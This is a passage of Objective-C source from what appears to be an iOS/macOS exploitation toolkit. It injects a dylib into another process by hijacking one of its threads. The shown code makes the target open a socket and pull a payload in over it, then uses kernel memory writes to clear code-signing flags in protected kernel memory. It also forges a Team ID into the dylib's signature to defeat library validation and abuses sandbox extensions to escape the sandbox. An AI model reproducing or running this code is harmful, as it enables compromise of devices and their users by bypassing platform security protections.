                }
            }
        }
        if (fileFd < 0) {
            /* Capture final errno/path for the report. */
            uint64_t errnoFn = 0;
            if (RCDuoResolveRemoteSymbol("__error", &errnoFn, NULL) &&
                RCDuoCallRemote(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, errnoFn, 0, 0, 0, 0,
                    &targetErrnoPointer, logger, NULL,
                    @"diag-errno-final")) {
                targetErrnoPointer &= kDuoUserVAMask;
                targetErrno = 0;
                if (targetErrnoPointer &&
                    RCDuoReadTargetMemoryViaAperture(targetProc,
                        targetErrnoPointer, &targetErrno,
                        sizeof(targetErrno), logger, NULL)) {
                    RCLog(logger,
                          @"RC DUO INJECT open_errno_final target_pid=%d errno=%u",
                          targetPID, targetErrno);
                }
            }
            memset(shownPath, 0, sizeof(shownPath));
            if (RCDuoReadTargetMemoryViaAperture(targetProc, pathBuffer,
                    shownPath, sizeof(shownPath) - 1, logger, NULL)) {
                RCLog(logger,
                      @"RC DUO INJECT open_path_final target_pid=%d path=%s",
                      targetPID, shownPath);
            }
            operationError = RCError(217, [NSString stringWithFormat:
                @"target open failed fd=%d path_source=%s env_length=%llu errno=%u path=%s",
                fileFd, envSource, (unsigned long long)envLength,
                targetErrno, shownPath]);
            goto cleanup;
        }
    }
    RCLog(logger,
          @"RC DUO INJECT file_open fd=%d path_source=%s target_pid=%d",
          fileFd, envSource, targetPID);

    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, socketFn,
            2, 1, 0, 0, &callResult, logger,
            &operationError, @"inject-socket")) goto cleanup;
    sockFd = (int32_t)(uint32_t)callResult;
    if (sockFd < 0) {
        operationError = RCError(218, [NSString stringWithFormat:
            @"target socket failed fd=%d", sockFd]);
        goto cleanup;
    }
    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, connectFn,
            (uint64_t)(uint32_t)sockFd, scratch + 0x80, 16, 0,
            &callResult, logger, &operationError,
            @"inject-connect")) goto cleanup;
    if ((int32_t)(uint32_t)callResult != 0) {
        operationError = RCError(218, [NSString stringWithFormat:
            @"target connect failed result=%d port=%u",
            (int32_t)(uint32_t)callResult, payloadPort]);
        goto cleanup;
    }
    RCLog(logger,
          @"RC DUO INJECT payload_connect port=%u target_pid=%d",
          payloadPort, targetPID);

    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn,
            (uint64_t)payloadSize, 0, 0, 0, &callResult, logger,
            &operationError, @"inject-malloc-payload")) goto cleanup;
    remoteBuffer = callResult & kDuoUserVAMask;
    if (!remoteBuffer) {
        operationError = RCError(219,
            @"target malloc returned null for payload buffer");
        goto cleanup;
    }
    while (received < payloadSize) {
        uint64_t readResult = 0;
        NSString *label = [NSString stringWithFormat:
            @"inject-read-%u", readCalls];
        if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, readFn,
                (uint64_t)(uint32_t)sockFd, remoteBuffer + received,
                (uint64_t)(payloadSize - received), 0, &readResult,
                logger, &operationError, label)) goto cleanup;
        int64_t count = (int64_t)readResult;
        if (count <= 0) {
            operationError = RCError(219, [NSString stringWithFormat:
                @"target read failed call=%u count=%lld received=%zu",
                readCalls, (long long)count, received]);
            goto cleanup;
        }
        received += (size_t)count;
        ++readCalls;
        if (readCalls > 4096) {
            operationError = RCError(219,
                @"target read exceeded call budget");
            goto cleanup;
        }
    }
    RCLog(logger,
          @"RC DUO INJECT payload_read bytes=%zu calls=%u served=%d target_pid=%d",
          received, readCalls, atomic_load(&server.served), targetPID);

    while (written < payloadSize) {
        uint64_t writeResult = 0;
        NSString *label = [NSString stringWithFormat:
            @"inject-write-%u", writeCalls];
        if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, writeFn,
                (uint64_t)(uint32_t)fileFd, remoteBuffer + written,
                (uint64_t)(payloadSize - written), 0, &writeResult,
                logger, &operationError, label)) goto cleanup;
        int64_t count = (int64_t)writeResult;
        if (count <= 0) {
            operationError = RCError(220, [NSString stringWithFormat:
                @"target write failed call=%u count=%lld written=%zu",
                writeCalls, (long long)count, written]);
            goto cleanup;
        }
        written += (size_t)count;
        ++writeCalls;
        if (writeCalls > 1024) {
            operationError = RCError(220,
                @"target write exceeded call budget");
            goto cleanup;
        }
    }
    RCLog(logger,
          @"RC DUO INJECT payload_write bytes=%zu calls=%u target_pid=%d",
          written, writeCalls, targetPID);

    if (fileFd >= 0) {
        if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, closeFn,
                (uint64_t)(uint32_t)fileFd, 0, 0, 0, &callResult,
                logger, &operationError, @"inject-close-file")) goto cleanup;
        fileFd = -1;
    }

    if (!RCReadSessionBegin(&operationError,
                            @"inject csflags read")) goto cleanup;
    readOK = RCRead64(targetProc + o->proc_ro, &rawRo,
                      &operationError, @"inject proc_ro");
    if (readOK) {
        ro = RCPointerForAccess(rawRo);
        if (!RCIsKernelPointer(ro)) {
            readOK = NO;
            operationError = RCError(221, [NSString stringWithFormat:
                @"target proc_ro pointer was invalid: 0x%016llx", rawRo]);
        }
    }
    if (readOK) {
        readOK = RCRead64(ro + 0x20, &originalQword,
                          &operationError, @"inject csflags qword");
    }
    /* proc_ro is allocated from the ZC_READONLY proc_ro zone.  A direct
     * kernel store faults/panics.  Walk the current pmap's kernel mapping of
     * ro+0x20 and use the current process's physical aperture alias (derived
     * from its own pmap tte - ttep, which is per-pmap under SPTM). */
    if (readOK) {
        /* proc_ro lives in kernel VA space, which is mapped by the kernel
         * root table (pmap_pt_attr_16k_kern), not by the user pmap root.
         * The exact 24A446 kernel_pmap_store is at 0xfffffff00b33cb90. */
        uint64_t kernelPmap = UINT64_C(0xfffffff00b33cb90) +
            krw_info().kernelSlide;
        readOK = RCDuoWalkPmapVA(kernelPmap, ro + 0x20,
                                 &csflagsPA, &csflagsAlias,
                                 logger, &operationError);
        if (readOK) {
            uint64_t aliasQword = 0;
            readOK = RCRead64(csflagsAlias, &aliasQword, &operationError,
                              @"inject csflags alias read") &&
                aliasQword == originalQword;
            if (!readOK && !operationError) {
                operationError = RCError(221,
                    @"proc_ro physical alias did not match expected value");
            }
            if (readOK) {
                RCLog(logger,
                      @"RC DUO INJECT csflags_alias ro=0x%016llx pa=0x%016llx alias=0x%016llx pmap=0x%016llx",
                      ro, csflagsPA, csflagsAlias, kernelPmap);
            }
        }
    }
    sessionEnded = RCReadSessionEnd(&sessionError,
                                    @"inject csflags read");
    if (!sessionEnded && !operationError) operationError = sessionError;
    if (!readOK || !sessionEnded) {
        if (!operationError) operationError = RCError(221,
            @"target proc_ro/csflags read failed");
        goto cleanup;
    }
    originalFlags = (uint32_t)(originalQword >> 32);
    patchedFlags = originalFlags & ~(UINT32_C(0x2000) | UINT32_C(0x10));
    RCLog(logger,
          @"RC DUO INJECT csflags target_pid=%d proc=0x%016llx ro=0x%016llx before=0x%08x after=0x%08x clear_mask=0x00002010",
          targetPID, targetProc, ro, originalFlags, patchedFlags);
    if (patchedFlags != originalFlags) {
        uint64_t patchedQword = (originalQword & UINT64_C(0xffffffff)) |
            ((uint64_t)patchedFlags << 32);
        if (!RCWrite64(csflagsAlias, patchedQword, &operationError,
                       @"inject csflags clear") ||
            !RCQuiesceTransport(180000, logger, &operationError,
                                @"inject-csflags-clear")) {
            goto cleanup;
        }
        csflagsPatched = YES;
        if (!RCReadSessionBegin(&operationError,
                                @"inject csflags verify")) goto cleanup;
        readOK = RCRead64(ro + 0x20, &readbackQword,
                          &operationError, @"inject csflags verify");
        sessionError = nil;
        sessionEnded = RCReadSessionEnd(&sessionError,
                                        @"inject csflags verify");
        if (!sessionEnded && !operationError) operationError = sessionError;
        if (!readOK || !sessionEnded || readbackQword != patchedQword) {
            if (!operationError) operationError = RCError(222,
                @"target csflags patch did not verify");
            goto cleanup;
        }
        RCLog(logger,
              @"RC DUO INJECT csflags_verified address=0x%016llx value=0x%016llx",
              ro + 0x20, readbackQword);
    }

    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, dlopenFn,
            pathBuffer, 2, 0, 0, &handle, logger, &operationError,
            @"inject-dlopen")) goto cleanup;
    uint64_t canonicalHandle = handle & kDuoUserVAMask;
    if (!handle || !canonicalHandle) {
        uint64_t errorString = 0, errorLength = 0;
        if (RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, dlerrorFn,
                0, 0, 0, 0, &errorString, logger, NULL,
                @"inject-dlerror")) {
            errorString &= kDuoUserVAMask;
            if (errorString &&
                RCDuoCallRemote(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, strlenFn, errorString, 0, 0, 0,
                    &errorLength, logger, NULL,
                    @"inject-dlerror-length") &&
                errorLength > 0 && errorLength < 500 && sockFd >= 0) {
                (void)RCDuoCallRemote(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, writeFn,
                    (uint64_t)(uint32_t)sockFd, errorString,
                    errorLength, 0, &callResult, logger, NULL,
                    @"inject-dlerror-write");
            }
        }
        if (sockFd >= 0) {
            uint64_t ignored = 0;
            (void)RCDuoCallRemote(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending,
                pendingActive, closeFn, (uint64_t)(uint32_t)sockFd,
                0, 0, 0, &ignored, logger, NULL,
                @"inject-close-socket-failure");
            sockFd = -1;
        }
        operationError = RCError(223, [NSString stringWithFormat:
            @"target dlopen returned null handle=0x%016llx", handle]);
        goto cleanup;
    }
    if (sockFd >= 0) {
        if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, closeFn,
                (uint64_t)(uint32_t)sockFd, 0, 0, 0, &callResult,
                logger, &operationError, @"inject-close-socket")) goto cleanup;
        sockFd = -1;
    }
    RCLog(logger,
          @"RC DUO INJECT dlopen=PASS handle=0x%016llx target_pid=%d path_source=%s",
          handle, targetPID, envSource);
    success = YES;

cleanup:
    if (*pendingActive) {
        if (fileFd >= 0) {
            uint64_t ignored = 0;
            (void)RCDuoCallRemote(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending,
                pendingActive, closeFn, (uint64_t)(uint32_t)fileFd,
                0, 0, 0, &ignored, logger, NULL,
                @"cleanup-close-file");
            fileFd = -1;
        }
        if (sockFd >= 0) {
            uint64_t ignored = 0;
            (void)RCDuoCallRemote(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending,
                pendingActive, closeFn, (uint64_t)(uint32_t)sockFd,
                0, 0, 0, &ignored, logger, NULL,
                @"cleanup-close-socket");
            sockFd = -1;
        }
    } else {
        fileFd = -1;
        sockFd = -1;
    }
    if (csflagsPatched) {
        NSError *restoreError = nil;
        BOOL restored = csflagsAlias &&
            RCWrite64(csflagsAlias, originalQword,
                      &restoreError, @"inject csflags restore");
        if (restored &&
            RCQuiesceTransport(180000, logger, &restoreError,
                               @"inject-csflags-restore")) {
            csflagsPatched = NO;
            RCLog(logger,
                  @"RC DUO INJECT csflags_restored address=0x%016llx value=0x%016llx target_pid=%d",
                  ro + 0x20, originalQword, targetPID);
        } else {
            RCLog(logger,
                  @"RC DUO INJECT csflags_restore_failed=1 address=0x%016llx original=0x%016llx target_pid=%d reboot_required=1",
                  ro + 0x20, originalQword, targetPID);
            if (!operationError) operationError = restoreError ?:
                RCError(224, @"target csflags restore failed");
            success = NO;
        }
    }
    if (serverStarted) RCDuoPayloadServerStop(&server);
    if (serverStarted && server.messageLength > 0) {
        NSString *message = [[NSString alloc] initWithBytes:server.message
            length:server.messageLength encoding:NSUTF8StringEncoding];
        RCLog(logger, @"RC DUO INJECT target_message=%@",
              message ?: @"<non-utf8>");
    }
    if (!success) {
        NSError *reportedError = operationError ?:
            RCError(225, @"dylib injection failed");
        if (error) *error = reportedError;
        RCLog(logger, @"RC DUO INJECT FAIL target_pid=%d error=%@",
              targetPID, reportedError.localizedDescription ?: @"unknown");
    }
    return success;
}


static uint32_t RCDuoBE32(const uint8_t *p) {
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) |
           ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}
static void RCDuoPutBE32(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)(v >> 24); p[1] = (uint8_t)(v >> 16);
    p[2] = (uint8_t)(v >> 8); p[3] = (uint8_t)v;
}
static uint32_t RCDuoLE32(const uint8_t *p) {
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) |
           ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}
static void RCDuoPutLE32(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)v; p[1] = (uint8_t)(v >> 8);
    p[2] = (uint8_t)(v >> 16); p[3] = (uint8_t)(v >> 24);
}

/* Append a Team ID string to the embedded CodeDirectory of an ad-hoc signed
 * dylib.  AMFI's library-validation check compares the mapped file's team ID
 * (parsed from CS_CodeDirectory.teamOffset) against the mapping process's team
 * ID; an ad-hoc signature normally has no team ID and is always rejected.
 * The CodeDirectory itself is not covered by page hashes and ad-hoc signatures
 * have no CMS to sign it, so adding the caller process's team ID keeps every
 * page hash valid while satisfying the team-ID comparison. */
static BOOL RCDuoPatchDylibTeamID(const uint8_t *payload, size_t payloadSize,
                                  const char *teamID, BOOL makeAdhoc,
                                  uint8_t **outPayload, size_t *outSize,
                                  krw_log_block_t logger, NSError **error) {
    if (!payload || payloadSize < 0x40 || !teamID || !teamID[0] ||
        !outPayload || !outSize) {
        if (error) *error = RCError(280,
            @"team-id patch: invalid arguments");
        return NO;
    }
    size_t teamLen = strlen(teamID);
    if (teamLen == 0 || teamLen > 63) {
        if (error) *error = RCError(280,
            @"team-id patch: invalid team_id_length");
        return NO;
    }
    uint32_t magic = RCDuoLE32(payload);
    if (magic != 0xfeedfacfu) {
        if (error) *error = RCError(280, [NSString stringWithFormat:
            @"team-id patch: unsupported Mach-O magic=0x%08x", magic]);
        return NO;
    }
    uint32_t ncmds = RCDuoLE32(payload + 16);
    size_t lcOff = 32;
    int64_t sigOff = -1;
    uint32_t sigSize = 0;
    for (uint32_t i = 0; i < ncmds; ++i) {
        if (lcOff + 8 > payloadSize) break;
        uint32_t cmd = RCDuoLE32(payload + lcOff);
        uint32_t cmdsize = RCDuoLE32(payload + lcOff + 4);
        if (cmdsize < 8 || lcOff + cmdsize > payloadSize) break;
        if (cmd == 0x1du) {
            if (cmdsize < 16) break;
            sigOff = (int64_t)RCDuoLE32(payload + lcOff + 8);
            sigSize = RCDuoLE32(payload + lcOff + 12);
            break;
        }
        lcOff += cmdsize;
    }
    if (sigOff < 0 || sigSize < 0x30 ||
        (uint64_t)sigOff + sigSize > payloadSize) {
        if (error) *error = RCError(280,
            @"team-id patch: LC_CODE_SIGNATURE missing or out of range");
        return NO;
    }
    const uint8_t *sig = payload + sigOff;
    if (RCDuoBE32(sig) != 0xfade0cc0u) {
        if (error) *error = RCError(280, [NSString stringWithFormat:
            @"team-id patch: unexpected signature magic=0x%08x",
            RCDuoBE32(sig)]);
        return NO;
    }
    uint32_t sigLen = RCDuoBE32(sig + 4);
    uint32_t count = RCDuoBE32(sig + 8);
    if (sigLen < 12 || sigLen > sigSize || count == 0 || count > 32 ||
        12 + (uint64_t)count * 8 > sigLen) {
        if (error) *error = RCError(280,
            @"team-id patch: invalid embedded signature header");
        return NO;
    }
    uint32_t cdOff = 0, cdLen = 0;
    for (uint32_t i = 0; i < count; ++i) {
        uint32_t type = RCDuoBE32(sig + 12 + i * 8);
        uint32_t off = RCDuoBE32(sig + 12 + i * 8 + 4);
        if (type == 0) {
            if (off + 8 > sigLen) break;
            cdOff = off;
            cdLen = RCDuoBE32(sig + off + 4);
            break;
        }
    }
    if (!cdOff || !cdLen || (uint64_t)cdOff + cdLen > sigLen) {
        if (error) *error = RCError(280,
            @"team-id patch: CodeDirectory blob missing or invalid");
        return NO;
    }
    const uint8_t *cd = sig + cdOff;
    if (RCDuoBE32(cd) != 0xfade0c02u || cdLen < 0x40) {
        if (error) *error = RCError(280,
            @"team-id patch: invalid CodeDirectory magic");
        return NO;
    }
    uint32_t cdVersion = RCDuoBE32(cd + 8);
    if (cdVersion < 0x20100u) {
        if (error) *error = RCError(280, [NSString stringWithFormat:
            @"team-id patch: CodeDirectory version 0x%x lacks teamOffset",
            cdVersion]);
        return NO;
    }
    uint32_t addLen = (uint32_t)teamLen + 1;
    uint64_t oldCdEnd = (uint64_t)cdOff + cdLen;
    uint32_t oldFlags = RCDuoBE32(cd + 12);
    uint32_t newSigLen = 0;
    uint32_t keepCount = 0, keepType[32], keepOff[32], keepLen[32];
    if (makeAdhoc) {
        /* Rebuild an ad-hoc superblob: keep every embedded blob except the
         * CMS signature wrapper (CSSLOT_SIGNATURESLOT=0x10000), append the
         * forged team ID to the CodeDirectory and mark CS_ADHOC.  Keeping the
         * requirements/entitlements blobs preserves the CodeDirectory special
         * slot hashes. */
        for (uint32_t i = 0; i < count; ++i) {
            uint32_t type = RCDuoBE32(sig + 12 + i * 8);
            uint32_t off = RCDuoBE32(sig + 12 + i * 8 + 4);
            if (type == 0x10000u) {
                if (keepCount >= 32) {
                    if (error) *error = RCError(280,
                        @"team-id patch: too many embedded blobs");
                    return NO;
                }
                keepType[keepCount] = type;
                keepOff[keepCount] = off;
                keepLen[keepCount] = 8;
                keepCount++;
                continue;
            }
            if (type == 0) {
                if (keepCount >= 32) {
                    if (error) *error = RCError(280,
                        @"team-id patch: too many embedded blobs");
                    return NO;
                }
                keepType[keepCount] = type;
                keepOff[keepCount] = off;
                keepLen[keepCount] = cdLen + addLen;
                keepCount++;
                continue;
            }
            if (off + 8 > sigLen) {
                if (error) *error = RCError(280,
                    @"team-id patch: blob offset out of range");
                return NO;
            }
            uint32_t blen = RCDuoBE32(sig + off + 4);
            if (blen < 8 || (uint64_t)off + blen > sigLen ||
                keepCount >= 32) {
                if (error) *error = RCError(280,
                    @"team-id patch: invalid embedded blob length");
                return NO;
            }
            keepType[keepCount] = type;
            keepOff[keepCount] = off;
            keepLen[keepCount] = blen;
            keepCount++;
        }
        BOOL hasWrapper = NO;
        for (uint32_t i = 0; i < keepCount; ++i) {
            if (keepType[i] == 0x10000u) hasWrapper = YES;
        }
        if (!hasWrapper && keepCount < 32) {
            keepType[keepCount] = 0x10000u;
            keepOff[keepCount] = 0;
            keepLen[keepCount] = 8;
            keepCount++;
        }
        uint64_t totalLen = 12u + (uint64_t)keepCount * 8u;
        for (uint32_t i = 0; i < keepCount; ++i) totalLen += keepLen[i];
        if (totalLen > UINT32_MAX) {
            if (error) *error = RCError(280,
                @"team-id patch: ad-hoc signature too large");
            return NO;
        }
        newSigLen = (uint32_t)totalLen;
    } else {
        newSigLen = sigLen + addLen;
    }
    if ((uint64_t)sigOff + newSigLen > payloadSize ||
        newSigLen > sigSize) {
        if (error) *error = RCError(280,
            @"team-id patch: no room for appended team ID");
        return NO;
    }
    uint8_t *tmp = malloc(newSigLen);
    uint8_t *out = malloc(payloadSize);
    if (!tmp || !out) {
        free(tmp); free(out);
        if (error) *error = RCError(280,
            @"team-id patch: allocation failed");
        return NO;
    }
    memcpy(out, payload, payloadSize);
    if (makeAdhoc) {
        memset(tmp, 0, newSigLen);
        RCDuoPutBE32(tmp + 0, 0xfade0cc0u);
        RCDuoPutBE32(tmp + 4, newSigLen);
        RCDuoPutBE32(tmp + 8, keepCount);
        uint64_t cursor = 12u + (uint64_t)keepCount * 8u;
        for (uint32_t i = 0; i < keepCount; ++i) {
            RCDuoPutBE32(tmp + 12 + i * 8, keepType[i]);
            RCDuoPutBE32(tmp + 16 + i * 8, (uint32_t)cursor);
            if (keepType[i] == 0) {
                memcpy(tmp + cursor, cd, cdLen);
                uint8_t *ncd = tmp + cursor;
                RCDuoPutBE32(ncd + 4, cdLen + addLen);
                RCDuoPutBE32(ncd + 12, oldFlags | 0x2u);
                RCDuoPutBE32(ncd + 48, cdLen);
                memcpy(tmp + cursor + cdLen, teamID, addLen);
            } else if (keepType[i] == 0x10000u) {
                /* empty CSSLOT_SIGNATURESLOT blobwrapper (ad-hoc) */
                RCDuoPutBE32(tmp + cursor, 0xfade0b01u);
                RCDuoPutBE32(tmp + cursor + 4, 8);
            } else {
                memcpy(tmp + cursor, sig + keepOff[i], keepLen[i]);
            }
            cursor += keepLen[i];
        }
        memset(out + sigOff, 0, sigSize);
        memcpy(out + sigOff, tmp, newSigLen);
    } else {
        /* Copy header/index and CodeDirectory, then patch CD length + teamOffset
         * and append the team string; finally shift trailing blobs. */
        memcpy(tmp, sig, cdOff);
        memcpy(tmp + cdOff, cd, cdLen);
        RCDuoPutBE32(tmp + cdOff + 4, cdLen + addLen);
        RCDuoPutBE32(tmp + cdOff + 48, cdLen);
        memcpy(tmp + oldCdEnd, teamID, addLen);
        size_t tailStart = (size_t)oldCdEnd;
        size_t tailLen = sigLen - tailStart;
        memcpy(tmp + tailStart + addLen, sig + tailStart, tailLen);
        RCDuoPutBE32(tmp + 4, newSigLen);
        for (uint32_t i = 0; i < count; ++i) {
            uint8_t *entry = tmp + 12 + i * 8;
            uint32_t type = RCDuoBE32(entry);
            uint32_t off = RCDuoBE32(entry + 4);
            if (type == 0) continue;
            if (off >= oldCdEnd) RCDuoPutBE32(entry + 4, off + addLen);
        }
        memcpy(out + sigOff, tmp, newSigLen);
    }
    free(tmp);
    RCLog(logger,
          @"RC DUO INJECT dylib_patch mode=%@ team=%@ old_cd=%u new_cd=%u old_sig=%u new_sig=%u lc_datasize=%u cd_flags=0x%x version=0x%x",
          makeAdhoc ? @"adhoc" : @"keep-cms",
          [NSString stringWithUTF8String:teamID] ?: @"<bad>",
          cdLen, cdLen + addLen, sigLen, newSigLen, sigSize,
          oldFlags, cdVersion);
    *outPayload = out;
    *outSize = payloadSize;
    return YES;
}

static BOOL RCDuoKernelVAReadable(uint64_t va) {
    if (!RCIsKernelPointer(RCPointerForAccess(va))) return NO;
    uint64_t pa = 0, alias = 0;
    uint64_t kernelPmap = UINT64_C(0xfffffff00b33cb90) +
        krw_info().kernelSlide;
    NSError *error = nil;
    return RCDuoWalkPmapVA(kernelPmap, va, &pa, &alias, NULL, &error);
}

static void RCDuoReadDylibTeamID(const uint8_t *payload, size_t payloadSize,
                                 char *out, size_t outSize,
                                 krw_log_block_t logger) {
    if (out && outSize) out[0] = 0;
    if (!payload || payloadSize < 0x40 || !out || outSize < 2) return;
    if (RCDuoLE32(payload) != 0xfeedfacfu) return;
    uint32_t ncmds = RCDuoLE32(payload + 16);
    size_t lcOff = 32;
    int64_t sigOff = -1;
    uint32_t sigSize = 0;
    for (uint32_t i = 0; i < ncmds; ++i) {
        if (lcOff + 8 > payloadSize) return;
        uint32_t cmd = RCDuoLE32(payload + lcOff);
        uint32_t cmdsize = RCDuoLE32(payload + lcOff + 4);
        if (cmdsize < 8 || lcOff + cmdsize > payloadSize) return;
        if (cmd == 0x1du && cmdsize >= 16) {
            sigOff = (int64_t)RCDuoLE32(payload + lcOff + 8);
            sigSize = RCDuoLE32(payload + lcOff + 12);
            break;
        }
        lcOff += cmdsize;
    }
    if (sigOff < 0 || sigSize < 0x30 ||
        (uint64_t)sigOff + sigSize > payloadSize) return;
    const uint8_t *sig = payload + sigOff;
    if (RCDuoBE32(sig) != 0xfade0cc0u) return;
    uint32_t sigLen = RCDuoBE32(sig + 4);
    uint32_t count = RCDuoBE32(sig + 8);
    if (sigLen < 12 || sigLen > sigSize || count > 32 ||
        12 + (uint64_t)count * 8 > sigLen) return;
    for (uint32_t i = 0; i < count; ++i) {
        uint32_t type = RCDuoBE32(sig + 12 + i * 8);
        uint32_t off = RCDuoBE32(sig + 12 + i * 8 + 4);
        if (type != 0) continue;
        if ((uint64_t)off + 0x30 > sigLen) return;
        const uint8_t *cd = sig + off;
        if (RCDuoBE32(cd) != 0xfade0c02u) return;
        uint32_t cdLen = RCDuoBE32(cd + 4);
        uint32_t version = RCDuoBE32(cd + 8);
        uint32_t flags = RCDuoBE32(cd + 12);
        uint32_t teamOff = 0;
        if (version >= 0x20200u && cdLen >= 52) teamOff = RCDuoBE32(cd + 48);
        RCLog(logger,
              @"RC DUO INJECT source_dylib cd_len=%u version=0x%x flags=0x%x sig_len=%u blobs=%u team_off=%u",
              cdLen, version, flags, sigLen, count, teamOff);
        if (teamOff && teamOff < cdLen && (uint64_t)off + teamOff < sigLen) {
            const char *team = (const char *)(cd + teamOff);
            size_t maxLen = cdLen - teamOff;
            size_t len = strnlen(team, maxLen);
            if (len > 0 && len < outSize) {
                memcpy(out, team, len);
                out[len] = 0;
            }
        }
        return;
    }
}

static BOOL RCDuoStageLocalFile(const char *path, const uint8_t *bytes,
                               size_t size, krw_log_block_t logger,
                               NSError **error) {
    errno = 0;
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    int openErrno = errno;
    if (fd < 0) {
        struct stat st;
        memset(&st, 0, sizeof(st));
        int statRC = lstat(path, &st);
        RCLog(logger,
              @"RC DUO INJECT local_stage open_failed errno=%d lstat=%d uid=%u gid=%u mode=0%o",
              openErrno, statRC, (unsigned)st.st_uid,
              (unsigned)st.st_gid, (unsigned)(st.st_mode & 07777));
        if (unlink(path) == 0) {
            errno = 0;
            fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
            openErrno = errno;
        }
        if (fd < 0 && openErrno == EACCES) {
            errno = 0;
            char *token = sandbox_extension_issue_file(
                "com.apple.app-sandbox.read-write", path, 0);
            int issueErrno = errno;
            int64_t tokenHandle = -1;
            int hasToken = token != NULL;
            if (token) {
                tokenHandle = sandbox_extension_consume(token);
                free(token);
            }
            int consumeErrno = errno;
            RCLog(logger,
                  @"RC DUO INJECT local_stage issue_token ok=%d handle=%lld issue_errno=%d consume_errno=%d",
                  hasToken, (long long)tokenHandle, issueErrno, consumeErrno);
            if (tokenHandle >= 0) {
                errno = 0;
                fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
                openErrno = errno;
            }
        }
    }
    if (fd < 0) {
        if (error) *error = RCError(264, [NSString stringWithFormat:
            @"local sandbox-escaped open failed path=%s fd=%d errno=%d",
            path, fd, openErrno]);
        return NO;
    }
    size_t staged = 0;
    while (staged < size) {
        ssize_t wrote = write(fd, bytes + staged, size - staged);
        if (wrote > 0) {
            staged += (size_t)wrote;
            continue;
        }
        if (wrote < 0 && errno == EINTR) continue;
        break;
    }
    int writeErrno = errno;
    close(fd);
    if (staged != size) {
        if (error) *error = RCError(264, [NSString stringWithFormat:
            @"local payload write failed staged=%zu bytes=%zu errno=%d",
            staged, size, writeErrno]);
        return NO;
    }
    RCLog(logger,
          @"RC DUO INJECT local_stage_done path=%s bytes=%zu",
          path, staged);
    return YES;
}

static void RCDuoLogRemoteDlerror(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t dlerrorFn, uint64_t strlenFn, uint64_t targetProc,
    krw_log_block_t logger, NSString *label) {
    uint64_t errorString = 0, errorLength = 0;
    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, dlerrorFn,
            0, 0, 0, 0, &errorString, logger, NULL,
            [NSString stringWithFormat:@"%@-dlerror", label])) {
        return;
    }
    RCLog(logger, @"RC DUO INJECT dlerror_raw=0x%016llx %@",
          (unsigned long long)errorString, label);
    errorString &= kDuoUserVAMask;
    if (!errorString) return;
    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, strlenFn,
            errorString, 0, 0, 0, &errorLength, logger, NULL,
            [NSString stringWithFormat:@"%@-dlerror-len", label])) {
        return;
    }
    errorLength &= 0xffffffffULL;
    RCLog(logger, @"RC DUO INJECT dlerror_len=%llu %@",
          (unsigned long long)errorLength, label);
    if (errorLength == 0) return;
    char errBuf[1600];
    memset(errBuf, 0, sizeof(errBuf));
    size_t toRead = (size_t)errorLength + 1;
    if (toRead > sizeof(errBuf) - 1) toRead = sizeof(errBuf) - 1;
    size_t pageRemain = (size_t)(0x4000 - (errorString & 0x3fff));
    if (toRead > pageRemain) toRead = pageRemain;
    if (RCDuoReadTargetMemoryViaAperture(targetProc, errorString,
            errBuf, toRead, logger, NULL)) {
        errBuf[sizeof(errBuf) - 1] = 0;
        RCLog(logger, @"RC DUO INJECT dlerror=%s [%@]",
              errBuf, label);
    } else if ((errorString & 1ULL) &&
               RCDuoReadTargetMemoryViaAperture(targetProc,
                   errorString & ~1ULL, errBuf, toRead, logger, NULL)) {
        errBuf[sizeof(errBuf) - 1] = 0;
        RCLog(logger, @"RC DUO INJECT dlerror_aligned=%s [%@]",
              errBuf, label);
    } else {
        RCLog(logger, @"RC DUO INJECT dlerror_read_failed ptr=0x%016llx len=%llu [%@]",
              (unsigned long long)errorString,
              (unsigned long long)errorLength, label);
    }
}

static BOOL RCDuoOverlayCall(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t msgSend, uint64_t receiver, const char *selector,
    NSUInteger argc, uint64_t a1, uint64_t a2, uint64_t *result,
    krw_log_block_t logger, NSError **error, NSString *label) {
    uint64_t out = 0;
    BOOL ok = RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
        exceptionPort, pending, pendingActive, msgSend, receiver, selector,
        argc, a1, a2, 0, 0, &out, logger, error);
    RCLog(logger, @"RC DUO OVERLAY call=%@ sel=%s ok=%d ret=0x%016llx",
          label, selector, ok, (unsigned long long)out);
